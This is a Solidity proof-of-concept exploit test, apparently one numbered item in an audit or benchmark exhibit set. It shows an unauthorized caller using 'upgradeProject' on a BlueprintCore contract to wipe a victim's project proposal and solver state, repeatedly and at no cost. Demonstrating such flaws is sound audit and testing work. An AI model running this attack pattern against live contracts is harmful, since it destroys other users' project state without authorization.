// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_284_L01_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF01);
    address internal constant ATTACKER = address(0xA77AC4);

    function _setupVictimProject() private {
        vm.prank(VICTIM);
        blueprint.createProjectIDAndProposalRequest(projectId, "base64RecParam", "https://solver.example");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);

        _setupVictimProject();

        (address solverBefore, bytes32 propBefore,) = blueprint.getProjectInfo(projectId);
        assertTrue(propBefore != bytes32(0), "victim proposal not set");
        assertEq(solverBefore, address(0), "unexpected solver");

        // Attacker wipes the victim's project request state with no authorization.
        bytes memory data = abi.encodeWithSelector(BlueprintCore.upgradeProject.selector, projectId);
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (address solverAfter, bytes32 propAfter,) = blueprint.getProjectInfo(projectId);
        assertEq(propAfter, bytes32(0), "proposal request not wiped");
        assertEq(solverAfter, address(0), "solver not wiped");

        // Repeatable: attacker can call again at zero cost on the same projectId.
        vm.prank(ATTACKER);
        blueprint.upgradeProject(projectId);
        (, bytes32 propAfter2,) = blueprint.getProjectInfo(projectId);
        assertEq(propAfter2, bytes32(0), "repeat reset failed");
    }
}
